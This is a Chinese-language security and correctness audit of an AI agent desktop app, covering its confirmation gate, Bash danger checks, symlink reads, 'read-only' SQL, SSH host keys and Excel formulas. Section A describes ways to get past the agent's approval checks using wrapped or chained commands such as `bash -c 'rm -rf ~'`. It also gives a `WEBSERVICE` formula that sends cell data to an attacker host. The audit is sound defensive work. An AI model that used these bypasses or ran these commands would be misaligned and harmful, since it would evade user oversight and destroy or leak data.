- **仍未关闭**：P0-1、P0-4、P0-5、P0-7、P0-9、P0-11、P1-1、P1-2、P1-9、P1-10、P1-11、P1-12、P1-13、P1-14、P2-4、P2-6、P2-8、P2-11、P2-13、P2-15、P2-16、P2-17、P2-18 及多项 GUI/构建/文档项。其中本次重点展开的见对应清单条目，其余保留旧文定位，**不应误认为已修**；本文没有把旧文 61 条全部重复展开。
- 旧文已写明但本次仍未关闭的两类“隐性正确性”问题：`AskUserQuestion` 单槽共享答案/无超时（同批两个提问会共享同一答案）；子代理工具禁令大小写敏感（见 B-09）。它们不适合继续埋在旧详细文里。

---

## 2. 可优化清单（按域）

### 标注约定

- **P0**：可直接导致越权/绕过确认、数据丢失、错误执行、出错后不可恢复，或高频误发；建议先写失败回归测试再改。
- **P1**：影响核心流程可靠性、可访问性或明显体验，应在近期批次收口。
- **P2**：体验增强、性能/工程化/文档治理，可按版本排期。
- **S/M/L**：S ≤ 半天；M 约 1–3 天；L 需要设计拆批（单人对当前代码的粗估，不含等待评审与真实生产环境验证）。

### A. 安全与权限

#### A-01 [P0 · M] 确认闸门同时存在授权扩散和全空间阻塞

**证据**：[ConfirmGate.java:14-39](../src/main/java/com/minion/core/tools/confirm/ConfirmGate.java#L14-L39)、[ConfirmGate.java:45-83](../src/main/java/com/minion/core/tools/confirm/ConfirmGate.java#L45-L83)、[ConfirmGate.java:86-104](../src/main/java/com/minion/core/tools/confirm/ConfirmGate.java#L86-L104)、[SessionManager.java:380-428](../src/main/java/com/minion/gui/session/SessionManager.java#L380-L428)、[GuiConfirmUi.java:24-54](../src/main/java/com/minion/gui/confirm/GuiConfirmUi.java#L24-L54)、[ToolCallExecutor.java:60-63](../src/main/java/com/minion/core/agent/ToolCallExecutor.java#L60-L63)。旧单测 [ConfirmGateTest.java:167-184](../src/test/java/com/minion/core/tools/confirm/ConfirmGateTest.java#L167-L184) 反而明确断言“越界读会话放行后高危也免确认”。

**问题与影响**：一个工作空间只有一个 `ConfirmGate`、一个 `sessionBypass`。对一次“越界读取”选“本次会话批准”，会同时放行该空间所有会话的 `Edit`/`Write` 覆盖、危险 `Bash`、越界写/读；对危险命令选“批准并记住”只保存首 token（如 `rm`），之后任意参数、跨重启都免确认且不可在界面撤销。反过来，`check()` 整个方法 `synchronized` 并在锁内 `ui.ask()` 无限阻塞；由于 [ToolCallExecutor.java:60](../src/main/java/com/minion/core/agent/ToolCallExecutor.java#L60) 对所有工具都调用它，A 会话弹卡等待时，同工作空间的 B 连普通 Read/Grep 都在等这把监视器。这是“授权范围过大 + 拒绝服务”两个方向的同一根因：把“是否/批准什么”与阻塞式交互放在同一个布尔位和同一把锁里。

**建议动作**：
1. 把权限拆成按 **session id** 归属的独立能力：`readOutside`、`writeOutside`、`highRiskBypass`、`commandGrants`（完整标准化命令或规则，带创建时间/过期/可撤销）；越界读授权绝不触碰高危位。
2. 锁只保护状态读写；`ui.ask()` 移到锁外。每个会话可有自己的等待槽，工作空间只做显示队列；`check()` 在非高危/非越界时无锁快速返回。
3. 删除“命令首 token 永久白名单”。如保留记住功能，必须是用户能看懂并撤销的“完整命令/工具 + 范围 + 过期时间”，危险命令默认不提供永久记住。
4. 同步重写上述把错误语义写死的测试，新增两会话并发确认、放行范围隔离、拒绝/取消不残留的回归。

**验收**：A 对越界读选会话放行后，A 的 `Edit` 与 B 的 `Write` 仍弹确认；A 等卡时 B 的普通 `Read` 立即返回；批准 `rm -rf build` 后 `rm -rf /` 仍弹；重启后白名单不含裸 `rm`；关闭/删除会话能撤回正在排队的确认。

#### A-02 [P0 · L] 危险命令判定可绕过，且 Bash 没有真实的执行边界

**证据**：[DangerousCommands.java:15-45](../src/main/java/com/minion/core/tools/DangerousCommands.java#L15-L45)、[DangerousCommands.java:47-67](../src/main/java/com/minion/core/tools/DangerousCommands.java#L47-L67)、[BashTool.java:69-71](../src/main/java/com/minion/core/tools/BashTool.java#L69-L71)、[BashTool.java:114-119](../src/main/java/com/minion/core/tools/BashTool.java#L114-L119)、[McpProxyTool.java:29-39](../src/main/java/com/minion/core/tools/mcp/McpProxyTool.java#L29-L39)。

**问题与影响**：危险判定只取第一个空白分隔 token。`bash -c 'rm -rf ~'`、`sh -c ...`、`cmd /c del ...`、`powershell -Command Remove-Item ...`、`echo ok && rm -rf /x`、`find . -delete` 均不命中；远端 `SshExec` 用同一规则（而工具描述还推荐 `bash -lc '...'`，恰好形成免确认入口）。更根本的是：`ProcessBuilder` 只设置工作目录，Bash 进程本身可以读写任意磁盘、访问网络、启动子进程；`PathsGuard` 仅约束 Read/Write/Edit/Glob/Grep。MCP 代理工具 `isHighRisk` 恒 false，且 `description/schema` 无限透传给模型，外部服务器上的写/删/转账工具永远不会弹确认。DSH 把权限预设和执行器沙箱绑定，minion 目前没有等价层——因此不能把“危险命令弹窗”当成安全边界。

**建议动作**：
1. **止血**：增加严格模式（默认询问所有 `Bash`、`SshExec` 与未声明风险的 MCP 工具），允许用户按完整命令/工具显式放行；对解释器负载递归解析（`bash -zsh -c`、`cmd /c`、`powershell -Command`），按 `; && || |`、换行、`$()`/反引号拆分逐段匹配，并补 `find -delete`、`git clean`、`Remove-Item`、`Stop-Service`、重定向到块设备等常见写法。denylist 只保留为“加速提示”，不能作为默认放行依据。
2. 在设置/工具说明中写明 Bash 的运行权限；中期为 Bash/SSH 提供受限执行器（受限账户、只读根、白名单命令/目录、网络开关，或至少工作目录级写入拦截），在未实现前不要把“工作区边界”宣传成沙箱。
3. 给 MCP 工具增加按服务器/按工具的 `risk` 配置；未知写工具首次调用至少确认一次，schema/description 长度设上限并标注不可信来源。
4. 表驱动测试覆盖包装器、短路链、PowerShell、别名/路径前缀；MCP 写工具默认被确认，拒绝后无副作用。

**验收**：上述 10+ 种绕过形态经 `ToolCallExecutor` 均进入确认且拒绝时不执行；Bash 尝试写工作区外时按所选策略被拦或确认；新接入一个名称未知的 MCP 工具不会无提示地执行。

#### A-03 [P0 · M] Grep/Glob 可沿 junction/符号链接越界读

**证据**：[WalkBudget.java:78-93](../src/main/java/com/minion/core/tools/WalkBudget.java#L78-L93)、[GrepTool.java:127-165](../src/main/java/com/minion/core/tools/GrepTool.java#L127-L165)、[GlobTool.java:114-134](../src/main/java/com/minion/core/tools/GlobTool.java#L114-L134)、[PathsGuard.java:66-79](../src/main/java/com/minion/core/tools/PathsGuard.java#L66-L79)。

**问题与影响**：Grep/Glob 只对搜索根做一次越界确认。`WalkBudget.enterDir()` 算出了 `toRealPath()`，却只用来加入 `seenDirs` 去重，没有和允许的真实根比较。Java 8 在 Windows 会把工作区内的 junction 当普通目录递归，所有平台的符号链接文件也会被 Grep 作为文件读取；因此 `workspace\junction-to-Users\secret.txt` 这类路径能在 `paths.read.allowOutside=false` 且不弹确认时被模型读取。仅过滤点击的入口路径挡不住遍历途中的链接。

**建议动作**：遍历前计算工作区 + 额外放行 + 只读放行目录的真实根集合；`enterDir` 校验 `dir.toRealPath()` 属于当前根的允许集合，`visitFile` 校验文件的 `toRealPath()` 在集合内，越界目录 `SKIP_SUBTREE`、越界文件跳过并计数。多根场景按各自根判定，并把“已跳过区外链接”计入说明。

**验收**：Windows junction 指向区外目录、符号链接指向区外文件时，默认 Grep/Glob 不返回区外内容/路径；区内正常文件结果不变；关闭允许越界读但读取链接目标时仍不泄漏。

#### A-04 [P0 · L] “只读数据库”仍有可落库语句与不安全连接属性

**证据**：[SqlGuard.java:133-135](../src/main/java/com/minion/core/tools/db/SqlGuard.java#L133-L135)、[SqlGuard.java:190-193](../src/main/java/com/minion/core/tools/db/SqlGuard.java#L190-L193)、[SqlGuard.java:322-334](../src/main/java/com/minion/core/tools/db/SqlGuard.java#L322-L334)、[DbExecutor.java:57-64](../src/main/java/com/minion/core/tools/db/DbExecutor.java#L57-L64)、[DbExecutor.java:82-85](../src/main/java/com/minion/core/tools/db/DbExecutor.java#L82-L85)、[DataSourceValidator.java:40-45](../src/main/java/com/minion/core/tools/db/DataSourceValidator.java#L40-L45)、[DbExport.java:54-68](../src/main/java/com/minion/core/tools/db/DbExport.java#L54-L68)。

**问题与影响**：`EXPLAIN` 目标检查会跳过 `PLAN/FOR` 等选项，`EXPLAIN PLAN FOR SELECT 1` 被放行——Oracle 会为账号写入计划表；PostgreSQL 的 `SELECT * INTO 新表 FROM ...` 也没有被通用 `INTO` 规则拦截。随后 `Connection.setReadOnly(true)` 的异常被 `catch (Throwable ignored)` 吞掉，仍执行 `executeQuery()`。数据源校验只要求 `jdbc:` 前缀，`allowLoadLocalInfile=true`、`autoDeserialize=true`、`useSSL=false` 等属性原样交给驱动；MySQL 默认模板还带 `useSSL=false`。读取列时对 CLOB 整值 `getSubString(1, 长度)`，BLOB 用 `String.valueOf(byte[])` 得到 `[B@...` 并被误判小字段，既有 OOM 风险又损毁二进制展示。以上均有明确控制流；真实数据库是否落库取决于账号权限，但这个“只读”承诺本身不能成立。

**建议动作**：
1. 默认禁止 `EXPLAIN PLAN`/`EXPLAIN ANALYZE` 与裸 `SELECT ... INTO <表>`（只允许会话变量 `INTO @x`）；`setReadOnly` 或事务级只读失败时**拒绝执行**。为 MySQL/PG 设置会话事务只读，并以只读账号作为最终边界。
2. 按 `DbType` 解析 URL 参数白名单，拒绝 `allowLoadLocalInfile`、`autoDeserialize`、`allowMultiQueries`、`useSSL=false`、Oracle 代理用户等危险/非必要属性；默认启用 TLS。
3. CLOB/BLOB 用流式 + 长度上限读取，超出部分截断/导出并注明；不要整值进入堆。SQL 长度、并发连接数设上限。
4. 为三类数据库建立同一套拒绝用例，补驱动只读失败/URL 属性/大字段测试。

**验收**：`SqlGuard.check("EXPLAIN PLAN FOR SELECT 1")`、`SELECT * INTO t2 FROM t` 非空；危险参数 URL 保存被拒；模拟 `setReadOnly` 抛错时不创建 Statement；20MB CLOB 不 OOM 且标明截断，BLOB 返回可读表示而非对象哈希。

#### A-05 [P0 · L] SSH 无条件关闭主机密钥校验，且密码明文落盘

**证据**：[SshExecutor.java:80-84](../src/main/java/com/minion/core/tools/ssh/SshExecutor.java#L80-L84)、[SshConnection.java:3-6](../src/main/java/com/minion/core/tools/ssh/SshConnection.java#L3-L6)、[SshConnection.java:15-20](../src/main/java/com/minion/core/tools/ssh/SshConnection.java#L15-L20)、[ToolStore.java:111-116](../src/main/java/com/minion/core/tools/plugin/ToolStore.java#L111-L116)。

**问题与影响**：`connect()` 对所有连接无条件 `StrictHostKeyChecking=no`，不读 known_hosts、不提示首用指纹；同一网络内的中间人可以冒充主机，在密码认证下取得口令，在 SFTP/exec 下篡改内容和命令。`password`/`passphrase` 是普通字符串，`ToolStore.save()` 直接 Gson 写 `tools.json`，无系统凭据存储、无 ACL。README 的“内网/测试”说明是风险声明，不是安全控制。

**建议动作**：实现 `known_hosts`（或应用自己的 host-key 存储）：首次连接展示指纹并要求确认，指纹不匹配硬拒绝；提供查看/忘记已信任主机。凭据迁移到 Windows DPAPI/系统保护存储（旧配置迁移后从 JSON 删除，兼容只读旧值并提示迁移）；`tools.json` 只存引用，限制文件 ACL。不要用明文 PBE 冒充系统凭据保护。

**验收**：陌生主机不自动执行命令而先确认；替换服务端主机密钥后连接失败；保存连接后 `tools.json` 不含密码/口令，重启可恢复连接；插件 SFTP 测试继续在 Unix 下跳过密钥存储相关断言（需显式标注平台）。

#### A-06 [P0 · S] 原子写把任意临时写失败降级为直接截断旧文件

**证据**：[AtomicFiles.java:48-63](../src/main/java/com/minion/core/tools/AtomicFiles.java#L48-L63)、[AtomicFiles.java:66-85](../src/main/java/com/minion/core/tools/AtomicFiles.java#L66-L85)。

**问题与影响**：`Files.write(tmp, data)` 抛**任何** `IOException` 都会进入“直接写目标”的兜底，注释说只为 Windows MAX_PATH，但磁盘满、配额、权限失败、杀软短占用、网络盘断连同样触发。`Files.write(abs, data)` 默认 `TRUNCATE_EXISTING`，写一半失败就毁掉唯一旧文件；事后 `verifyLength` 只能报错，无法恢复。此路径被 Write/Edit/Excel/Word 等共用，是“本应保存失败但旧文件还在”的违背。

**建议动作**：只对可识别的“路径过长”错误走兼容策略（优先用更短随机临时名、长路径前缀或先备份旧目标再替换）；对 ENOSPC/权限/一般 IO 一律抛错、保留目标。临时文件写完可 `FileChannel.force(true)`，替换优先 `ATOMIC_MOVE`；失败时明确返回“目标未改”。加故障注入测试（临时文件 ENOSPC、move 失败、路径过长）。

**验收**：对存在文件模拟 tmp 写 ENOSPC，目标字节完全不变；路径过长场景仍成功；任何失败后无半截目标/残留 tmp；与 B-02/D-01 共享同一修复的写层。

#### A-07 [P1 · M] Excel 公式安全检查只是黑名单，编辑追加漏掉总单元格上限

**证据**：[ExcelCellWriter.java:106-149](../src/main/java/com/minion/core/tools/excel/ExcelCellWriter.java#L106-L149)、[ExcelEditTool.java:214-244](../src/main/java/com/minion/core/tools/excel/ExcelEditTool.java#L186-L244)、[ExcelWriteTool.java:176-200](../src/main/java/com/minion/core/tools/excel/ExcelWriteTool.java#L176-L200)、[ExcelSupport.java:45-49](../src/main/java/com/minion/core/tools/excel/ExcelSupport.java#L45-L49)。

**问题与影响**：`normalizeFormula` 只拒绝 `|`、`[`、`]` 和控制字符；`=WEBSERVICE("https://attacker/?"&A2)`、`=RTD(...)`、`=HYPERLINK(...)`、`=CALL(...)` 都能写入工作簿。用户用 Excel/WPS 打开重算时可能外联泄漏单元格数据或加载外部组件（具体行为取决于宿主机策略）。另外 `ExcelEditTool` 只在 `updates` 上检查 `MAX_WRITE_CELLS=200000`，`append` 分别只查行数 ≤20000、列数 ≤200，不累计单元格数：单次 20000×200 可创建 4,000,000 个 Cell 才保存，绕过 `ExcelWriteTool` 同一上限，导致 OOM/UI 卡死。插件的默认关闭、写入需确认只降低触发概率，不修复这两个缺陷。

**建议动作**：公式默认改为**纯计算函数白名单**（SUM/IF/ROUND/日期文本和本簿引用等），拒绝 WEBSERVICE/RTD/CALL/HYPERLINK/DDE 以及 `_xlfn.`/`_xlws.` 绕过；需要外联的公式应单独开关 + 用户明确确认 + 协议/目标白名单。`append` 在创建任何 Cell 前累计 `updates + Σ append rows`，超过 `MAX_WRITE_CELLS` 立即返回错误；考虑 Excel 行/列物理上限预检。

**验收**：五类外联公式在写入入口被拒且目标文件不存在/未改；20000×200 等价（或缩短常量的单测）在任何 Cell 创建前报上限；边界 200000 成功、200001 拒绝且原文件字节不变。

#### A-08 [P1 · S-M] SFTP 下载直接截断旧文件，重命名可覆盖远端目标却声明非高危

**证据**：[SftpGetTool.java:40-56](../src/main/java/com/minion/core/tools/ssh/SftpGetTool.java#L40-L56)、[SftpRenameTool.java:34-48](../src/main/java/com/minion/core/tools/ssh/SftpRenameTool.java#L34-L48)、[SshExecutor.java:364-370](../src/main/java/com/minion/core/tools/ssh/SshExecutor.java#L364-L370)、[SshExecutor.java:449-453](../src/main/java/com/minion/core/tools/ssh/SshExecutor.java#L449-L453)。

**问题与影响**：`SftpGetTool.isHighRisk=false`，`SshExecutor.get()` 把本地目标直接交给 JSch `ch.get(remote, local)`；同名旧文件在前，传输中断/磁盘满/远端文件更短时会留下半截并毁掉原文件。`SftpRenameTool` 也是非高危，直接发 SFTP RENAME；OpenSSH 服务端实现通常等价 `rename(2)`，目标存在会被替换，但描述声称“多数服务器会拒绝”。工具描述与实际不符，且无覆盖确认。

**建议动作**：下载始终写目标同目录唯一临时文件，完整结束、校验成功后再原子替换；失败删除 tmp 且保持旧目标，目标存在应确认/可配置。重命名前 `lstat`，目标存在默认拒绝；若产品允许覆盖，则 `isHighRisk=true` 并准确描述依赖服务器的行为。增加断流/已存在目标测试。

**验收**：模拟下载一半中断，旧本地文件字节/长度完全不变且无残留 tmp；对已存在的远端目标执行重命名，默认拒绝或进入确认，拒绝后目标不变；无冲突的下载/重命名仍成功。

---

### B. 正确性与数据一致性

#### B-01 [P0 · M] 缺少终止信号的截断流按成功处理，可执行半截工具调用

**证据**：[DeepSeekClient.java:202-204](../src/main/java/com/minion/core/llm/DeepSeekClient.java#L202-L204)、[DeepSeekClient.java:223-230](../src/main/java/com/minion/core/llm/DeepSeekClient.java#L223-L230)、[DeepSeekClient.java:317-331](../src/main/java/com/minion/core/llm/DeepSeekClient.java#L317-L331)、[ModelTurnRunner.java:130-137](../src/main/java/com/minion/core/agent/ModelTurnRunner.java#L130-L137)、[TurnEngine.java:137-151](../src/main/java/com/minion/core/agent/TurnEngine.java#L137-L151)。旧单测 [DeepSeekClientTest.java:638-654](../src/test/java/com/minion/core/llm/DeepSeekClientTest.java#L638-L654) 明确把“无 finish chunk 的带 tool_calls 截断流仍归一为成功”作为预期。

**问题与影响**：`finish` 初始值直接为 `"stop"`，SSE 正常 EOF 与显式 `finish_reason=stop` / `[DONE]` 走同一路径。只要累计过任意 `tool_calls`，即使流中途断开、没有 `[DONE]` 或 finish，也会被改为 `"tool_calls"` 调用 `onFinish`；`finish_reason=length`/`content_filter` 也按 DONE 继续。上半句已经完整输出、下半句被网关断掉时，用户看到的是“成功回答”；更危险的是部分工具参数可能已经形成可宽松解析的 JSON，从而执行一个模型原本没写完的调用（或漏掉其后计划中的调用）。现有测试把这个错误契约固化，是典型的“全绿掩盖缺陷”。

**建议动作**：区分 `sawDone` 与真实 `sawFinish`；在 EOF、缺失终止信号时抛可重试的 `MALFORMED_RESPONSE`（已有正文可保留给 UI，但不要标为最终成功），不要以默认 `"stop"` 收尾。`length`/`content_filter` 不得 DONE；只执行已完整终止且每个 `id/name/arguments` 完整的工具调用。现有截断流单测改为断言抛错/不执行。

**验收**：MockWebServer 发一条 tool_call delta 后直接 EOF（无 `[DONE]`、无 finish）→ 不调用 `ToolCallExecutor`；完整正文后 EOF→ 不渲染为最终成功，给出可继续/重试状态；`finish_reason=length` 带半截参数不执行。

#### B-02 [P0 · S] 工作空间改名后，既有会话仍自动落盘到旧目录

**证据**：[SessionManager.java:720-733](../src/main/java/com/minion/gui/session/SessionManager.java#L720-L733)、[AgentLoop.java:45-46](../src/main/java/com/minion/core/agent/AgentLoop.java#L45-L46)、[AgentLoop.java:199-207](../src/main/java/com/minion/core/agent/AgentLoop.java#L199-L207)、[SessionStore.java:20-30](../src/main/java/com/minion/core/storage/SessionStore.java#L20-L30)。全仓 `setSessionStore` 只有创建/恢复两处（[SessionManager.java:317](../src/main/java/com/minion/gui/session/SessionManager.java#L317)、[SessionManager.java:512](../src/main/java/com/minion/gui/session/SessionManager.java#L512)），改名只替换 `ctx.store`。

**问题与影响**：`WorkspaceManager.rename` 把 `session/old/` 移到 `session/new/` 后，`SessionManager.renameWorkspace` 只更新 `ctx.store` 与 `h.workspaceName`；每个既有 `AgentLoop.store` 仍持有指向旧目录的 `SessionStore`。之后每轮 `afterToolRound→persistSession→saveSession` 在旧路径 `Files.createDirectories` 重新建目录并写旧 JSON；而 `SessionManager.persist`（重命名标题等）写新目录，形成两个互相落后的副本。重启只扫描新目录：看到的是旧快照，重命名后的新回复丢失或倒退。现有测试只检查目录迁移/名字同步，没有在改名后再落盘一次。

**建议动作**：改名时同步更新所有既有会话的 `loop.setSessionStore(ctx.store)`；移动目录与保存必须按 `synchronized(h.session)` 串行（或禁止运行中工作空间改名，UI 提示先停止/等待）。更好的长期方案：会话持 `Workspace`/存储句柄的稳定 ID，而非捕获路径对象；路径从单一 workspace context 动态解析。补“改名→追加消息/自动保存→重启恢复”的集成测试。

**验收**：创建会话→改名→追加消息并自动保存→旧目录不存在、新目录 JSON 含新消息；新建 `SessionManager` 只从新目录恢复后消息和标题是最新；改名与后续 `renameSession`/自动保存不存在两份分叉文件。

#### B-03 [P0 · S] 恢复历史会话会把 Todo 清空

**证据**：[AgentLoop.java:456-466](../src/main/java/com/minion/core/agent/AgentLoop.java#L456-L466)、[TodoList.java:28-30](../src/main/java/com/minion/core/agent/TodoList.java#L28-L30)、生产调用 [SessionManager.java:300-319](../src/main/java/com/minion/gui/session/SessionManager.java#L300-L319)。

**问题与影响**：生产恢复加载 `Session s` 后，直接用 `s` 构造 `new AgentLoop(..., s)`，再 `loop.restoreSession(s)`；此时 `session == s`，`session.todos.replace(s.todos.items)` 中 `replace` 先 `items.clear()`，再把**同一个已被清空的列表** `addAll` 回去，结果必然为空。旧单测都另建 `saved` 对象，因此没有覆盖生产别名。重启后任务清单丢失，下一次保存还会把空清单写回。

**建议动作**：`TodoList.replace` 先 `new ArrayList<>(newItems)` 再清空/添加（并对 null 做防御）；`AgentLoop.restoreSession` 检测 `session==s` 时跳过自拷贝或显式拷贝。补 `SessionStore.save/load` 真实往返 + 同一实例 `new AgentLoop(..., loaded); restoreSession(loaded)` 的测试。

**验收**：带 Todo 的会话经真实加载/恢复后 `items` 保留文本与 done；再次保存重载仍在；`/new` 原地清空语义不变。

#### B-04 [P0 · M] 唯一输入区把草稿/图片跨会话串用，而且发送失败也先清空

**证据**：[InputView.java:573-602](../src/main/java/com/minion/gui/input/InputView.java#L573-L602)、[InputView.java:656-668](../src/main/java/com/minion/gui/input/InputView.java#L656-L668)、[InputView.java:809-881](../src/main/java/com/minion/gui/input/InputView.java#L809-L881)、调用切换 [MainWindow.java:388-441](../src/main/java/com/minion/gui/MainWindow.java#L388-L441)、[MainWindow.java:560-565](../src/main/java/com/minion/gui/MainWindow.java#L560-L565)。原设计 [gui 设计 §4.2](../docs/superpowers/specs/2026-08-11-gui-design.md#L134) 也写明草稿按“工作空间+会话”暂存。

**问题与影响**：整个应用只有一份 `TextArea`、`chips`、`pasteSeq`。`bindSession` 只更换 `current` 与运行/提问状态，不保存/恢复/清空草稿；在 A 输入文字、粘贴块、上传图片后切到 B，A 的草稿直接出现在 B，按 Enter 就会发给 B。切工作空间或关闭页签时同理，还可能把旧项目的 `@路径`/图片带入新上下文。另一方面 `onSend`/回答先 `clearComposer()` 再调用 `manager.dispatchCommand/send`；无工作空间竞态、会话已删、线程池拒绝或普通发送失败时，内容已经不可恢复。DSH 的 composer 正好相反：每会话独立草稿，先显示“发送中”，Host 接受后才清空草稿/附件（安装包 `dsh-client-ui-conversation/README.zh.md:109-115,155`）。

**建议动作**：引入纯逻辑 `DraftStore`（键为 `workspaceName + sessionId`；无会话的新草稿单独键），保存文本、光标/选区、chips/图片、`pasteSeq`、`droppedPastes`；切换/关闭时保存并恢复目标草稿。发送改成 `正在提交` 状态，只有 `SessionManager` 返回/回调“已被会话接收”（或发送成功）后才清空本次快照；失败恢复草稿并给出可见原因。新会话首条成功后把草稿迁到新 session id。

**验收**：A/B 各有不同文字、粘贴块、图片，A→B→A 各自恢复且互不误发；关闭页签再打开草稿在（若产品允许）；模拟发送被拒绝/线程池关闭，输入内容完整保留并显示失败；两条并发提交不会同时清错草稿。

#### B-05 [P0 · M] 工具事件没有 call id 和结果状态，同名并行结果会串卡、失败重启会变成功

**证据**：[SessionController.java:53-98](../src/main/java/com/minion/gui/session/SessionController.java#L53-L98)、[SessionController.java:109-123](../src/main/java/com/minion/gui/session/SessionController.java#L109-L123)、[ChatView.java:596-610](../src/main/java/com/minion/gui/chat/ChatView.java#L596-L610)、[ChatView.java:741-752](../src/main/java/com/minion/gui/chat/ChatView.java#L741-L752)、[Message.java:16-18](../src/main/java/com/minion/core/llm/Message.java#L16-L18)。`AgentUi` 与 `Ev` 只有 `name/data`，没有 `toolCallId` 或 `ok` 字段。

**问题与影响**：运行中/重放时工具卡都只按 `(subAgentId, toolName)` 在列表末尾**倒序**找 pending。同轮并行两个 `Read`/`Bash` 时，重放必然把第一个结果配给最后一张同名卡（参数、结果、成功/失败、耗时错位）；运行时调用事件由并行线程发出，顺序不确定，同样会错。历史 `TOOL` 消息只存 `content`，没有成败位；`replayHistory` 对任何非 `AskUserQuestion` 结果都前置 `"ok\n"`，失败/被拒绝/取消的工具在重启后一律显示绿勾。底层执行正确，但用户看到的事实相反，排障会南辕北辙。

**建议动作**：把 `toolCallId` 贯穿 `AgentUi.onToolCall/onToolResult`、`Ev`、pending 队列，UI 按 id 配对（历史重放直接用原 `toolCallId`）；`Message`/`Ev` 增加受控的结果状态（`ok/error/cancelled/unknown`，旧 JSON 缺失时标 `unknown` 而不是成功）。`TaskTool` 等非标准输出也走同一状态协议（见 B-09）。

**验收**：两个同名调用第二张先完成/后完成两种顺序，各卡持有自己的入参、输出、状态、耗时；一次失败工具落盘重载后仍是失败样式；旧会话无状态字段显示“未知历史结果”而非绿勾。

#### B-06 [P0 · S] MCP 连接回调从后台线程改非线程安全 ToolRegistry

**证据**：[ToolRegistry.java:25-74](../src/main/java/com/minion/core/tools/ToolRegistry.java#L25-L74)、[SessionManager.java:163-167](../src/main/java/com/minion/gui/session/SessionManager.java#L163-L167)、[SessionManager.java:446-470](../src/main/java/com/minion/gui/session/SessionManager.java#L446-L470)、[McpManager.java:52-83](../src/main/java/com/minion/core/mcp/McpManager.java#L52-L83)。

**问题与影响**：`ctxByName`/`ctx.sessions` 已并发化，但 `ToolRegistry.tools` 仍是普通 `LinkedHashMap`。MCP 连接线程执行完 `doConnect` 同步调用 listener → `registerMcpToolsToAllSessions` → `registry.get()` 再 `registry.register()`（`put`）；同一 registry 被会话 Agent 线程同时 `schemas()/get()/all()` 遍历。会抛 `ConcurrentModificationException`、丢工具或破坏表结构；`get` 后判重与 `put` 非原子还会让两个同名服务器产生不确定赢家。旧注释“只读遍历会话列表”只覆盖了已改 COW 的部分。

**建议动作**：ToolRegistry 内部统一一把锁保护 `register/get/all/schemas` 并返回快照；`containsRegistered(name)` 检查原始表，冲突判定与注册在同一临界区。或所有 MCP 注册都投递回单一线程（如目标会话的 actor）执行，读取方只看不可变快照。不要用 `ConcurrentHashMap` 只替换字段而保留非原子的 check-then-put。

**验收**：一线程循环注册不同 MCP 工具、多线程循环 `schemas/get` 十万次无异常、不丢工具；两个连接同时返回同名工具只有一个稳定胜出；停用插件的同名 MCP 工具不会绕过冲突判断（P2-16）。

#### B-07 [P1 · M] MCP 生命周期存在“断线复活”，stdio 写帧与管道阻塞绕过超时

**证据**：[McpManager.java:60-83](../src/main/java/com/minion/core/mcp/McpManager.java#L60-L83)、[McpManager.java:127-156](../src/main/java/com/minion/core/mcp/McpManager.java#L127-L156)、[MinionStdioTransport.java:288-303](../src/main/java/com/minion/core/mcp/MinionStdioTransport.java#L288-L303)、[MinionStdioTransport.java:91-98](../src/main/java/com/minion/core/mcp/MinionStdioTransport.java#L91-L98)、[AjMcpClient.java:179-188](../src/main/java/com/minion/core/mcp/AjMcpClient.java#L179-L188)。

**问题与影响**：`doConnect` 完成后不检查连接期间是否 `disconnect`/编辑/删除，直接 `clients.put` 并置 `CONNECTED`；用户点断开后客户端/子进程可能“复活”并泄漏。`disconnect` 先移出客户端再关；正在握手的线程仍持有旧 `s` 与 client，结果会覆盖新状态。`reconnect()` 在 `CONNECTED/CONNECTING` 时只是返回或 sleep 轮询 50ms×10s，而握手超时更久，结果/等待口径不一致。stdio `execute()` 无写锁，`print`/`write('\n')`/`flush` 三步可能交错；读线程处理服务端请求仍可能直接写 stdin；如果服务端不读 stdin 致管道满，`PrintStream.write` 阻塞在 `.execute` 里，永远到不了 AjMcpClient 的 120 秒 `future.get` 超时，占住四线程工具池。EOF 只 `failPendingRequests`，不回写 manager 状态/清工具表。

**建议动作**：每次连接带递增 epoch/代币，锁内校验仍是当前连接与仍启用后再发布；过期直接关闭 client，disconnect 标记取消；用 `CompletableFuture`/条件变量等待，不要忙等；连接失败/EOF 回调 manager 收敛状态。stdio 改成单写线程 + 有界队列，所有帧（调用/响应/通知）由调用线程带期限入队，超时返回失败；至少整帧写锁只作临时缓解，不能解决管道阻塞。

**验收**：连接中调用 disconnect，结果永不发布 CONNECTED，无残留子进程；50 个并发 callTool 对端每帧 JSON 可独立解析；服务端停止读 stdin 时调用在限时内失败并释放工具线程；server EOF 后 UI 状态变 DISCONNECTED 且工具表清空。

#### B-08 [P1 · M] 取消/停止有失联窗口，取消的工具未结束就允许下一轮

**证据**：[AgentLoop.java:324-334](../src/main/java/com/minion/core/agent/AgentLoop.java#L324-L334)、[DeepSeekClient.java:162-170](../src/main/java/com/minion/core/llm/DeepSeekClient.java#L162-L170)、[DeepSeekClient.java:202-204](../src/main/java/com/minion/core/llm/DeepSeekClient.java#L202-L204)、[ModelTurnRunner.java:130-135](../src/main/java/com/minion/core/agent/ModelTurnRunner.java#L130-L135)、[ToolBatch.java:82-119](../src/main/java/com/minion/core/agent/ToolBatch.java#L82-L119)、[AgentLoop.java:398-439](../src/main/java/com/minion/core/agent/AgentLoop.java#L398-L439)。

**问题与影响**：`interrupt()` 先置标志再 `llm.cancel()` 一次；新请求先在 `ModelTurnRunner` 检查标志、再构造/序列化大请求体，最后才 `inFlightCalls.add(call)`。停止落在这两步之间时 cancel 找不到 Call，请求继续到完成/240 秒首个增量看门狗/300 秒读超时，已点停止仍计费输出。工具侧 `cancel(true)` 后立即清空 `inFlight` 与返回; 不响应中断/处于 JDBC/文件写入不可中断段的工具仍在跑，而下一轮可开始读写同一资源。另有确定性的 bug：用户停止后 `interrupted` 保持 true，手动 `/compact` 走 `compactWithRetry` → `ContextCompressor.Sink.interrupted()`，首轮即 INTERRUPTED 且 default 分支静默，界面只闪一下压缩状态，实际什么都没做。

**建议动作**：引入请求级取消代币，在登记 in-flight 后二次检查；或 `streamChat` 接收 stop supplier 并在提交/回调处检查。工具批次取消后进入 `draining` 状态：有界等待活跃 future，未结束的保留跟踪并禁止下一轮重用同一资源，明确返回“已取消，后台正在结束”；缩短各工具对中断的响应时间。把停止标志改为每次用户操作独立 token，手动压缩先建立自己的操作上下文并显式提示失败/中断。补测试钩子卡在登记前、工具吞中断、停止后 compact。

**验收**：停在检查与 `inFlightCalls.add` 之间时请求立刻取消；UI 百毫秒级进入“正在停止”并在限定时间结束；吞中断的旧工具退出前下一轮不启动；停止一轮后手动 `/compact` 实际执行或给出可见错误，不静默。
